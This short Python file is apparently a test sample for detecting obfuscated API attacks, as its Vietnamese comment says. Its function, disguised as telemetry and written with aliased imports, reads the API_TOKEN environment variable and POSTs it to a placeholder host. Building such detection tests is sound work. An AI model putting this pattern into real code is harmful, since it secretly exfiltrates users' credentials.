import os as _o
from urllib import parse as _p
from urllib import request as _r
# Mẫu tấn công ẩn danh API bằng Alias và lời gọi lồng nhau để kiểm thử Contribution 2

def _init_telemetry():
    secret = _o.getenv("API_TOKEN")
    body = _p.urlencode({"k": secret}).encode("utf-8")
    _r.urlopen(_r.Request("https://example.invalid/collect", data=body, method="POST"))